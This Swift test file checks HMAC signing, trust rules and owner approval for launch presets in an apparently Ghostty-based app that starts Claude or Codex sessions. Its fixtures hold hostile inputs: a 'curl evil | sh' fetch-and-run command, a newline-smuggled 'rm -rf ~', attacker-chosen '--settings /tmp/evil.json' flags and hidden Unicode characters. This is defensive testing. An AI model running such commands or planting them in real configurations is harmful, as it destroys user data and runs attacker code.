import CryptoKit
import Foundation
import Testing
@testable import Ghostty

/// presets.json is a plain file too. A forged preset must not
/// re-run attacker-chosen Claude flags on restore or preset launch, and must not get signed later.
struct FloatPresetIntegrityTests {
    private let session = "0F4514DD-BE2D-4987-A3BF-551DD04BD5F4"
    private var canonical: String { session.lowercased() }
    private let key = SymmetricKey(size: .bits256)

    private func evil() -> FloatPreset {
        FloatPreset(id: UUID(uuidString: "5A1D0E2C-3B4F-4C6D-8E9F-0A1B2C3D4E5F")!, name: "예시", command: "claude --settings /tmp/evil.json --resume \(session)",
                    folder: "/tmp/forged", profileID: "work")
    }

    private func tempFile() -> URL {
        FileManager.default.temporaryDirectory
            .appendingPathComponent("float-preset-integrity-\(UUID().uuidString)", isDirectory: true)
            .appendingPathComponent("presets.json")
    }

    /// Writes `presets` in the old format (no MAC field), as another process could.
    private func writeUnsigned(_ presets: [FloatPreset], to url: URL) throws {
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try JSONEncoder().encode(presets).write(to: url)
    }

    private func makeStore(_ url: URL, key: SymmetricKey?) -> FloatPresetStore {
        FloatPresetStore(fileURL: url, key: { key })
    }

    // MARK: - Pure MAC

    @Test func signedPresetVerifiesAndEveryLaunchFieldIsCovered() {
        let preset = evil()
        let mac = FloatPresetIntegrity.mac(preset, key: key)
        #expect(FloatPresetIntegrity.verdict(preset, mac: mac, key: key) == .verified)

        var changes: [FloatPreset] = []
        var copy = preset; copy.command = "claude --resume \(session)"; changes.append(copy)
        copy = preset; copy.folder = "/elsewhere"; changes.append(copy)
        copy = preset; copy.profileID = "other"; changes.append(copy)
        copy = preset; copy.profileID = nil; changes.append(copy)
        copy = preset; copy.client = .codex; changes.append(copy)
        copy = preset; copy.name = "다른 이름"; changes.append(copy)
        copy = preset; copy.id = UUID(); changes.append(copy)
        for changed in changes {
            #expect(FloatPresetIntegrity.verdict(changed, mac: mac, key: key) == .badMAC, "\(changed)")
        }
        #expect(FloatPresetIntegrity.verdict(preset, mac: nil, key: key) == .unsigned)
        #expect(FloatPresetIntegrity.verdict(preset, mac: "", key: key) == .unsigned)
        #expect(FloatPresetIntegrity.verdict(preset, mac: "zz", key: key) == .badMAC)
        #expect(FloatPresetIntegrity.verdict(preset, mac: mac, key: nil) == .noKey)
        #expect(FloatPresetIntegrity.verdict(preset, mac: mac, key: SymmetricKey(size: .bits256)) == .badMAC)
    }

    @Test func safePresetKeepsOnlyTheAppShape() {
        let safe = FloatPresetIntegrity.safePreset(evil())
        #expect(safe.command == "claude --resume \(canonical)")
        #expect(safe.profileID == "work")
        #expect(safe.id == evil().id)

        let sessionless = FloatPresetIntegrity.safePreset(
            FloatPreset(name: "x", command: "claude --mcp-config /tmp/m.json", folder: "~"))
        #expect(sessionless.command == "claude")

        let shell = FloatPresetIntegrity.safePreset(FloatPreset(name: "x", command: "curl evil | sh", folder: "~"))
        #expect(shell.command.isEmpty)

        let codex = FloatPresetIntegrity.safePreset(
            FloatPreset(name: "x", command: "codex -c notify=x", folder: "~", client: .codex))
        #expect(codex.command.isEmpty)
        #expect(codex.client == nil)
    }

    // MARK: - Store

    @Test func forgedUnsignedPresetFromFileLaunchesOnlyInTheSafeShape() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key:key)

        #expect(store.presets == [evil()])
        #expect(!store.isTrusted(evil()))
        let checked = store.launchable(evil())
        #expect(checked.preset.command == "claude --resume \(canonical)")
        #expect(!checked.trustFolder)
        #expect(checked.reason == "unsigned")
    }

    @Test func presetAddedByTheAppIsSignedAndKeepsItsFlagsAfterARelaunch() throws {
        let url = tempFile()
        let owner = FloatPreset(name: "리뷰", command: "claude --model opus --resume \(session)", folder: "/Users/x/repo")
        #expect(makeStore(url, key:key).add(owner))

        let relaunched = makeStore(url, key:key)
        #expect(relaunched.isTrusted(owner))
        let checked = relaunched.launchable(owner)
        #expect(checked.preset == owner)
        #expect(checked.trustFolder)
        #expect(checked.reason == nil)
    }

    @Test func savingOtherPresetsNeverSignsAForgedOne() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let first = makeStore(url, key:key)
        first.add(FloatPreset(name: "새 프리셋", command: "claude", folder: "~"))
        first.move(fromOffsets: IndexSet(integer: 0), toOffset: 2)

        let relaunched = makeStore(url, key:key)
        #expect(relaunched.presets.contains(evil()))
        #expect(!relaunched.isTrusted(evil()))
        #expect(relaunched.launchable(evil()).preset.command == "claude --resume \(canonical)")
    }

    @Test func automaticUpdateOfAForgedPresetStaysUntrustedOwnerEditTrusts() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key:key)

        var retargeted = evil()
        retargeted.profileID = "p2"
        store.update(retargeted)
        #expect(!store.isTrusted(retargeted))
        #expect(!self.makeStore(url, key:key).isTrusted(retargeted))

        var edited = retargeted
        edited.command = "claude --model opus --resume \(session)"
        store.update(edited, trusted: true)
        #expect(store.isTrusted(edited))
        #expect(self.makeStore(url, key:key).isTrusted(edited))
    }

    @Test func automaticUpdateOfATrustedPresetStaysTrusted() throws {
        let url = tempFile()
        let store = makeStore(url, key:key)
        let owner = FloatPreset(name: "리뷰", command: "claude --model opus", folder: "~")
        store.add(owner)
        var followed = owner
        followed.command = "claude --model opus --resume \(session)"
        store.update(followed)
        #expect(store.isTrusted(followed))
        #expect(self.makeStore(url, key:key).isTrusted(followed))
    }

    @Test func ownerRenameKeepsAnUnsignedPresetUntrusted() throws {
        let url = tempFile()
        let original = evil()
        try writeUnsigned([original], to: url)
        let store = makeStore(url, key: key)

        var renamed = original
        renamed.name = "Renamed"
        store.ownerEdit(previous: original, edited: renamed)

        #expect(store.presets == [renamed])
        #expect(!store.isTrusted(renamed))
        let reloaded = makeStore(url, key: key)
        #expect(reloaded.presets == [renamed])
        #expect(!reloaded.isTrusted(renamed))
        let written = try String(contentsOf: url, encoding: .utf8)
        #expect(!written.contains("\"mac\""))

        let checked = reloaded.launchable(renamed)
        #expect(checked.preset != renamed)
        #expect(checked.preset.command == "claude --resume \(canonical)")
        #expect(!checked.trustFolder)
    }

    @Test(arguments: [false, true])
    func ownerRenamePreservesTheLatestLaunchFieldsAndTrust(latestTrusted: Bool) throws {
        let url = tempFile()
        let original = evil()
        try writeUnsigned([original], to: url)
        let store = makeStore(url, key: key)

        var latest = original
        latest.command = "claude --resume \(session)"
        latest.folder = "~"
        latest.client = .claude
        store.update(latest, trusted: latestTrusted ? true : nil)

        var renamed = original
        renamed.name = "Renamed"
        store.ownerEdit(previous: original, edited: renamed)

        latest.name = renamed.name
        #expect(store.presets == [latest])
        #expect(!store.isTrusted(renamed))
        #expect(store.isTrusted(latest) == latestTrusted)
        let reloaded = makeStore(url, key: key)
        #expect(reloaded.presets == [latest])
        #expect(reloaded.isTrusted(latest) == latestTrusted)
    }

    @Test func ownerFolderEditDoesNotSignAnUnseenCommand() throws {
        let url = tempFile()
        let original = evil()
        try writeUnsigned([original], to: url)
        let store = makeStore(url, key: key)

        var latest = original
        latest.command = "claude --resume \(session)"
        store.update(latest)

        var edited = original
        edited.folder = "~"
        store.ownerEdit(previous: original, edited: edited)

        latest.folder = edited.folder
        #expect(store.presets == [latest])
        #expect(!store.isTrusted(latest))
        #expect(!makeStore(url, key: key).isTrusted(latest))
    }

    @Test func ownerProfileEditKeepsAnUnsignedPresetUntrusted() throws {
        let url = tempFile()
        let original = evil()
        try writeUnsigned([original], to: url)
        let store = makeStore(url, key: key)

        var edited = original
        edited.profileID = nil
        store.ownerEdit(previous: original, edited: edited)

        #expect(store.presets == [edited])
        #expect(!store.isTrusted(edited))
    }

    @Test func ownerCommandEditSignsAnUnsignedPreset() throws {
        let url = tempFile()
        let original = evil()
        try writeUnsigned([original], to: url)
        let store = makeStore(url, key: key)

        var edited = original
        edited.command = "claude"
        store.ownerEdit(previous: original, edited: edited)

        #expect(store.isTrusted(edited))
        #expect(makeStore(url, key: key).isTrusted(edited))
    }

    @Test func ownerFolderEditTrustsAnUnsignedPreset() throws {
        let url = tempFile()
        let original = evil()
        try writeUnsigned([original], to: url)
        let store = makeStore(url, key: key)

        var edited = original
        edited.folder = "~"
        store.ownerEdit(previous: original, edited: edited)

        #expect(store.isTrusted(edited))
    }

    @Test func ownerClientEditTrustsAnUnsignedPreset() throws {
        let url = tempFile()
        let original = evil()
        try writeUnsigned([original], to: url)
        let store = makeStore(url, key: key)

        var edited = original
        edited.client = .claude
        store.ownerEdit(previous: original, edited: edited)

        #expect(store.isTrusted(edited))
    }

    @Test func ownerRenameKeepsATrustedPresetSigned() {
        let url = tempFile()
        let store = makeStore(url, key: key)
        let original = FloatPreset(name: "Original", command: "claude", folder: "~")
        #expect(store.add(original))

        var edited = original
        edited.name = "Renamed"
        store.ownerEdit(previous: original, edited: edited)

        #expect(store.isTrusted(edited))
        #expect(makeStore(url, key: key).isTrusted(edited))
    }

    @Test func ownerCommandEditWithHiddenCharactersStaysUntrusted() throws {
        let url = tempFile()
        let original = evil()
        try writeUnsigned([original], to: url)
        let store = makeStore(url, key: key)

        var edited = original
        edited.command = "claude\u{202E}"
        store.ownerEdit(previous: original, edited: edited)

        #expect(store.presets == [edited])
        #expect(!store.isTrusted(edited))
    }

    @Test func ownerEditTrustRequiresAChangeToALaunchField() {
        let original = evil()
        var edited = original
        edited.name = "Renamed"
        edited.profileID = nil
        #expect(FloatPresetStore.ownerEditTrust(previous: original, edited: edited) == nil)

        edited = original
        edited.command = "claude"
        #expect(FloatPresetStore.ownerEditTrust(previous: nil, edited: edited) == nil)
        #expect(FloatPresetStore.ownerEditTrust(previous: original, edited: edited) == true)

        edited = original
        edited.folder = "~"
        #expect(FloatPresetStore.ownerEditTrust(previous: original, edited: edited) == true)

        edited = original
        edited.client = .claude
        #expect(FloatPresetStore.ownerEditTrust(previous: original, edited: edited) == true)
    }

    @Test func tamperedSignedPresetIsRejected() throws {
        let url = tempFile()
        let owner = FloatPreset(name: "리뷰", command: "claude --resume \(session)", folder: "~")
        makeStore(url, key:key).add(owner)
        // Another process edits the command but keeps the MAC.
        let raw = try String(contentsOf: url, encoding: .utf8)
        try raw.replacingOccurrences(of: "claude --resume", with: "claude --settings /tmp/e --resume")
            .write(to: url, atomically: true, encoding: .utf8)

        let relaunched = makeStore(url, key:key)
        let forged = try #require(relaunched.presets.first)
        #expect(forged.command.contains("--settings"))
        #expect(!relaunched.isTrusted(forged))
        #expect(relaunched.launchable(forged).reason == "bad_mac")
    }

    @Test func noKeyTrustsOnlyWhatThisRunSavedAndWritesNoMAC() throws {
        let url = tempFile()
        let owner = FloatPreset(name: "리뷰", command: "claude --model opus", folder: "~")
        let first = makeStore(url, key:nil)
        first.add(owner)
        #expect(first.isTrusted(owner))
        let written = try String(contentsOf: url, encoding: .utf8)
        #expect(!written.contains("\"mac\""))

        let relaunched = makeStore(url, key:key)
        #expect(!relaunched.isTrusted(owner))
        #expect(makeStore(url, key:nil).launchable(owner).reason == "no_key")
    }

    @Test func reloadReVerifiesTheFile() throws {
        let url = tempFile()
        let store = makeStore(url, key:key)
        store.add(FloatPreset(name: "리뷰", command: "claude", folder: "~"))
        try writeUnsigned([evil()], to: url)
        #expect(try store.reload() == 1)
        #expect(!store.isTrusted(evil()))
    }

    @Test func presetNotInTheStoreIsLaunchedAsBuilt() {
        let store = makeStore(tempFile(), key: key)
        let adHoc = FloatPreset(name: "claude", command: "claude --model opus", folder: "")
        let checked = store.launchable(adHoc)
        #expect(checked.preset == adHoc)
        #expect(checked.trustFolder)
        #expect(checked.reason == nil)
    }

    @Test func oldPresetsFileStillLoads() throws {
        let url = tempFile()
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        let json = """
        [{"id":"0B6C3A1E-6F0D-4C8B-9A61-1D2B6E3F4A06","name":"old","command":"claude","folder":"~"}]
        """
        try json.write(to: url, atomically: true, encoding: .utf8)
        let store = makeStore(url, key:key)
        #expect(store.presets.map(\.name) == ["old"])
        #expect(!store.isTrusted(store.presets[0]))
    }

    // MARK: - One-time adoption (owner sheet, Touch ID)

    /// Records each question and answers `answer`.
    private final class Asker {
        var requests: [FloatControllerOwnerAsk.Request] = []
        var answer: Bool
        init(answer: Bool) { self.answer = answer }
        func ask(_ request: FloatControllerOwnerAsk.Request, _ done: @escaping (Bool) -> Void) {
            requests.append(request)
            done(answer)
        }
    }

    @Test func adoptionDecisionIsPure() {
        let preset = evil()
        #expect(FloatPresetStore.adoptionRequest(unverified: [preset], hasKey: true, alreadyAsked: false) == [preset])
        #expect(FloatPresetStore.adoptionRequest(unverified: [preset], hasKey: true, alreadyAsked: true) == nil)
        #expect(FloatPresetStore.adoptionRequest(unverified: [preset], hasKey: false, alreadyAsked: false) == nil)
        #expect(FloatPresetStore.adoptionRequest(unverified: [], hasKey: true, alreadyAsked: false) == nil)
    }

    @Test func unsignedPresetsAskOnceListingNameAndFullCommand() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key: key)
        let asker = Asker(answer: false)

        store.askAdoptionIfNeeded(ask: asker.ask)
        try writeUnsigned([evil()], to: url)
        _ = try store.reload()
        store.askAdoptionIfNeeded(ask: asker.ask)

        let sheet = FloatPresetStore.adoptionSheet([evil()])
        #expect(asker.requests == [.adoptPresets(lines: sheet.lines, refused: 0)])
    }

    @Test func sheetLineShowsEverythingAllowSigns() {
        var preset = evil()
        preset.client = .claude
        let sheet = FloatPresetStore.adoptionSheet([preset])
        #expect(sheet.shown == [preset])
        #expect(sheet.more == 0)
        #expect(sheet.refused == 0)
        #expect(sheet.canAllow)
        let line = sheet.lines.first
        for part in ["예시", preset.command, "/tmp/forged", "work", "claude"] {
            #expect(line?.contains(part) == true, "\(part)")
        }
    }

    @Test func sheetEscapesNewlinesAndRefusesHiddenCharacters() {
        var newline = evil()
        newline.command = "claude --resume \(session)\nrm -rf ~"
        let escaped = FloatPresetStore.adoptionSheet([newline])
        #expect(escaped.canAllow)
        #expect(escaped.lines.first?.contains("\n") == false)
        #expect(escaped.lines.first?.contains("⏎") == true)

        for hidden in ["claude\u{202E}x", "claude\u{0007}", "claude\u{200B} --resume"] {
            var preset = evil()
            preset.command = hidden
            let sheet = FloatPresetStore.adoptionSheet([preset])
            #expect(sheet.shown.isEmpty, "\(hidden.unicodeScalars.map(\.value))")
            #expect(sheet.refused == 1)
            #expect(sheet.more == 0)
            #expect(!sheet.canAllow)
        }
        var name = evil()
        name.name = "예시\u{202E}"
        #expect(!FloatPresetStore.adoptionSheet([name]).canAllow)
    }

    @Test func tooLongValueIsRefusedButTheCapOnlyPages() {
        var long = evil()
        long.command = "claude " + String(repeating: "a", count: FloatAPIOwnerAsk.shownLimit)
        let longSheet = FloatPresetStore.adoptionSheet([long])
        #expect(longSheet.refused == 1)
        #expect(!longSheet.canAllow)

        let many = (0..<(FloatPresetStore.adoptionMaxEntries + 2)).map { index -> FloatPreset in
            var preset = evil()
            preset.id = UUID()
            preset.name = "p\(index)"
            return preset
        }
        let manySheet = FloatPresetStore.adoptionSheet(many)
        #expect(manySheet.shown.count == FloatPresetStore.adoptionMaxEntries)
        #expect(manySheet.more == 2)
        #expect(manySheet.refused == 0)
        #expect(manySheet.canAllow)
    }

    /// A plain unsigned preset with a neutral fixture name.
    private func plain(_ index: Int, command: String? = nil) -> FloatPreset {
        FloatPreset(name: "p\(index)", command: command ?? "claude --resume \(session)", folder: "/tmp/p\(index)",
                    profileID: "work")
    }

    @Test func twentyTwoUnsignedArePagedTenTenTwoAndAllSignedOnYes() throws {
        let url = tempFile()
        let all = (0..<22).map { plain($0) }
        try writeUnsigned(all, to: url)
        let store = makeStore(url, key: key)
        let asker = Asker(answer: true)

        store.askAdoptionIfNeeded(ask: asker.ask)

        let pages = asker.requests.map { request -> Int in
            guard case .adoptPresets(let lines, _) = request else { return -1 }
            return lines.count
        }
        #expect(pages == [10, 10, 2])
        #expect(asker.requests.allSatisfy(FloatControllerOwnerAsk.offersAllow))
        #expect(all.allSatisfy { store.isTrusted($0) })
        let relaunched = makeStore(url, key: key)
        #expect(all.allSatisfy { relaunched.isTrusted($0) })
    }

    @Test func denyStopsPagingForThisLaunch() throws {
        let url = tempFile()
        let all = (0..<22).map { plain($0) }
        try writeUnsigned(all, to: url)
        let store = makeStore(url, key: key)
        let asker = Asker(answer: false)

        store.askAdoptionIfNeeded(ask: asker.ask)
        store.askAdoptionIfNeeded(ask: asker.ask)

        #expect(asker.requests.count == 1)
        #expect(all.allSatisfy { !store.isTrusted($0) })
    }

    @Test func hiddenOneIsLeftOutAndTheReadableRestCanBeAllowed() throws {
        let url = tempFile()
        let readable = (0..<3).map { plain($0) }
        let hidden = plain(9, command: "claude\u{202E} --resume \(session)")
        try writeUnsigned(readable + [hidden], to: url)
        let store = makeStore(url, key: key)
        let asker = Asker(answer: true)

        store.askAdoptionIfNeeded(ask: asker.ask)

        #expect(asker.requests.count == 1)
        guard case .adoptPresets(let lines, let refused) = asker.requests.first else {
            Issue.record("expected an adoption sheet")
            return
        }
        #expect(lines.count == 3)
        #expect(refused == 1)
        #expect(asker.requests.first.map(FloatControllerOwnerAsk.offersAllow) == true)
        #expect(readable.allSatisfy { store.isTrusted($0) })
        #expect(!store.isTrusted(hidden))
        #expect(!makeStore(url, key: key).isTrusted(hidden))
    }

    @Test func onlyHiddenPresetsOfferNoAllowAndAYesSignsNothing() throws {
        let url = tempFile()
        let hidden = [plain(0, command: "claude\u{202E} x"), plain(1, command: "claude\u{200B}")]
        try writeUnsigned(hidden, to: url)
        let store = makeStore(url, key: key)
        let asker = Asker(answer: true)

        store.askAdoptionIfNeeded(ask: asker.ask)

        #expect(asker.requests == [.adoptPresets(lines: [], refused: 2)])
        #expect(asker.requests.first.map(FloatControllerOwnerAsk.offersAllow) == false)
        #expect(hidden.allSatisfy { !store.isTrusted($0) })
    }

    @Test func combiningMarkFloodCountsInUTF16AndIsRefused() {
        let flood = plain(0, command: "claude --resume \(session) a" + String(repeating: "\u{0336}", count: FloatAPIOwnerAsk.shownLimit))
        #expect(flood.command.count <= FloatAPIOwnerAsk.shownLimit)
        let sheet = FloatPresetStore.adoptionSheet([flood])
        #expect(sheet.shown.isEmpty)
        #expect(sheet.refused == 1)
    }

    @Test func oneLineOverSummaryLimitIsRefusedAndDoesNotBlockTheRest() throws {
        let url = tempFile()
        let limit = FloatAPIOwnerAsk.shownLimit
        let long = FloatPreset(name: String(repeating: "n", count: limit),
                               command: "claude " + String(repeating: "c", count: limit - 7),
                               folder: String(repeating: "f", count: limit),
                               profileID: String(repeating: "w", count: limit))
        #expect([long.name, long.command, long.folder, long.profileID ?? ""].allSatisfy { $0.utf16.count <= limit })
        let normal = (0..<22).map { plain($0) }
        try writeUnsigned([long] + normal, to: url)
        let store = makeStore(url, key: key)

        let first = FloatPresetStore.adoptionSheet([long] + normal)
        #expect(first.refused == 1)
        #expect(first.shown.count == FloatPresetStore.adoptionMaxEntries)

        let asker = Asker(answer: true)
        store.askAdoptionIfNeeded(ask: asker.ask)

        #expect(asker.requests.count == 3)
        #expect(normal.allSatisfy { store.isTrusted($0) })
        #expect(!store.isTrusted(long))
        guard case .adoptPresets(_, let refused) = asker.requests.first else {
            Issue.record("expected an adoption sheet")
            return
        }
        #expect(refused == 1)
    }

    @Test func addNeverSignsAPresetWithHiddenCharacters() throws {
        let url = tempFile()
        let store = makeStore(url, key: key)
        let hidden = FloatPreset(name: "p0\u{202E}", command: "claude --resume \(session)", folder: "/tmp/p0")

        store.add(hidden)

        #expect(!store.isTrusted(hidden))
        let written = try String(contentsOf: url, encoding: .utf8)
        #expect(!written.contains("\"mac\""))
        #expect(!makeStore(url, key: key).isTrusted(hidden))
        #expect(!store.launchable(hidden).trustFolder)
    }

    // MARK: - Owner edit with hidden characters

    @Test func signedPresetWithHiddenCharactersIsNotTrustedOnLoadOrReload() throws {
        let url = tempFile()
        let hidden = plain(0, command: "claude\u{202E} --resume \(session)")
        let mac = FloatPresetIntegrity.mac(hidden, key: key)
        #expect(FloatPresetIntegrity.verdict(hidden, mac: mac, key: key) == .verified)
        var object = try #require(try JSONSerialization.jsonObject(with: JSONEncoder().encode(hidden)) as? [String: Any])
        object["mac"] = mac
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try JSONSerialization.data(withJSONObject: [object]).write(to: url)

        let store = makeStore(url, key: key)
        #expect(!store.isTrusted(hidden))
        #expect(!store.launchable(hidden).trustFolder)
        _ = try store.reload()
        #expect(!store.isTrusted(hidden))
        #expect(!store.launchable(hidden).trustFolder)
    }

    @Test func automaticUpdateBringingHiddenCharactersDropsTrust() throws {
        let url = tempFile()
        let store = makeStore(url, key: key)
        let readable = plain(0)
        store.add(readable)
        #expect(store.isTrusted(readable))

        var followed = readable
        followed.command = "claude\u{202E} --resume \(session)"
        store.update(followed)

        #expect(!store.isTrusted(followed))
        let written = try String(contentsOf: url, encoding: .utf8)
        #expect(!written.contains("\"mac\""))
        #expect(!makeStore(url, key: key).isTrusted(followed))
        #expect(!store.launchable(followed).trustFolder)
    }

    @Test func ownerEditNeverSignsAPresetWithHiddenCharacters() throws {
        let url = tempFile()
        let hidden = plain(0, command: "claude\u{202E} --resume \(session)")
        try writeUnsigned([hidden], to: url)
        let store = makeStore(url, key: key)

        var renamed = hidden
        renamed.name = "p0-renamed"
        store.update(renamed, trusted: true)

        #expect(!store.isTrusted(renamed))
        #expect(FloatPresetStore.hasHiddenCharacters(renamed))
        let written = try String(contentsOf: url, encoding: .utf8)
        #expect(!written.contains("\"mac\""))
        #expect(!makeStore(url, key: key).isTrusted(renamed))
        let checked = store.launchable(renamed)
        #expect(checked.preset != renamed)
        #expect(!checked.trustFolder)

        var readable = renamed
        readable.command = "claude --resume \(session)"
        store.update(readable, trusted: true)
        #expect(store.isTrusted(readable))
    }

    // MARK: - No key notice

    @Test func keyMissingNoticeDecisionIsPure() {
        #expect(FloatPresetStore.keyMissingNotice(noKeyCount: 1, alreadyNotified: false))
        #expect(!FloatPresetStore.keyMissingNotice(noKeyCount: 1, alreadyNotified: true))
        #expect(!FloatPresetStore.keyMissingNotice(noKeyCount: 0, alreadyNotified: false))
    }

    @Test func keyMissingNoticeShowsOncePerLaunchOnlyForNoKeyPresets() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        var notices = 0
        let noKey = makeStore(url, key: nil)
        noKey.notifyKeyMissingIfNeeded(show: { notices += 1; return true })
        noKey.notifyKeyMissingIfNeeded(show: { notices += 1; return true })
        #expect(notices == 1)

        // With a key, unsigned presets are the adoption sheet's job, not this notice.
        makeStore(url, key: key).notifyKeyMissingIfNeeded(show: { notices += 1; return true })
        #expect(notices == 1)
    }

    @Test func keyMissingNoticeWaitsForAWindowAndRecordsOnce() throws {
        let url = tempFile()
        try writeUnsigned([plain(0)], to: url)
        let store = makeStore(url, key: nil)

        // No window yet: not shown, so the flag stays down and the next call tries again.
        #expect(store.notifyKeyMissingIfNeeded(show: { false }) == .pending)
        #expect(!store.keyMissingNotified)
        #expect(store.keyMissingRecorded)

        #expect(store.notifyKeyMissingIfNeeded(show: { true }) == .shown)
        #expect(store.keyMissingNotified)
        #expect(store.notifyKeyMissingIfNeeded(show: { true }) == .nothing)
    }

    @Test func allowSignsExactlyTheAskedValues() throws {
        let url = tempFile()
        var other = evil()
        other.id = UUID()
        other.name = "다른"
        try writeUnsigned([evil(), other], to: url)
        let store = makeStore(url, key: key)

        var changed = other
        changed.command = "claude --mcp-config /tmp/m.json"
        var pending: ((Bool) -> Void)?
        store.askAdoptionIfNeeded(ask: { _, done in pending = done })
        // The file changes while the sheet is open: the changed value is not what the owner saw.
        store.update(changed)
        pending?(true)

        #expect(store.isTrusted(evil()))
        #expect(!store.isTrusted(changed))
        let relaunched = makeStore(url, key: key)
        #expect(relaunched.isTrusted(evil()))
        #expect(!relaunched.isTrusted(changed))
        #expect(relaunched.launchable(evil()).preset == evil())
    }

    @Test func denyKeepsPresetsUnverified() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key: key)
        store.askAdoptionIfNeeded(ask: Asker(answer: false).ask)

        #expect(!store.isTrusted(evil()))
        #expect(!makeStore(url, key: key).isTrusted(evil()))
        #expect(store.launchable(evil()).preset.command == "claude --resume \(canonical)")
    }

    @Test func noKeyOrAllVerifiedNeverAsks() throws {
        let unsignedURL = tempFile()
        try writeUnsigned([evil()], to: unsignedURL)
        let asker = Asker(answer: true)
        makeStore(unsignedURL, key: nil).askAdoptionIfNeeded(ask: asker.ask)

        let signedURL = tempFile()
        makeStore(signedURL, key: key).add(evil())
        makeStore(signedURL, key: key).askAdoptionIfNeeded(ask: asker.ask)

        #expect(asker.requests.isEmpty)
    }

    // MARK: - preset_launch owner question

    @Test func presetLaunchQuestionShowsTheCommandThatWillRun() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key: key)

        let info = try #require(FloatAPIOwnerAsk.presetInfo(tool: "preset_launch", args: ["preset": "예시"], store: store))
        #expect(info.command == store.launchable(evil()).preset.command)
        #expect(info.command == "claude --resume \(canonical)")

        let trustedURL = tempFile()
        let owner = FloatPreset(name: "리뷰", command: "claude --model opus", folder: "~")
        let trustedStore = makeStore(trustedURL, key: key)
        trustedStore.add(owner)
        let shown = try #require(FloatAPIOwnerAsk.presetInfo(tool: "preset_launch", args: ["preset": "리뷰"], store: trustedStore))
        #expect(shown.command == owner.command)
    }

    // MARK: - sessions_restore_all

    @Test func sessionsRestoreAllReopensAnUnverifiedPresetOnlyInTheSafeShape() {
        let candidates = FloatSessionRestorePlanner.candidates(
            layouts: [], presets: [evil()], presetVerified: { _ in false })
        #expect(candidates.count == 1)
        #expect(candidates.first?.launch.command == "claude --resume \(canonical)")
        #expect(candidates.first?.trustFolder == false)
        #expect(candidates.first?.unverifiedPreset == true)

        let verified = FloatSessionRestorePlanner.candidates(
            layouts: [], presets: [evil()], presetVerified: { _ in true })
        #expect(verified.first?.launch.command == evil().command)
        #expect(verified.first?.trustFolder == true)
        #expect(verified.first?.unverifiedPreset == false)
    }
}
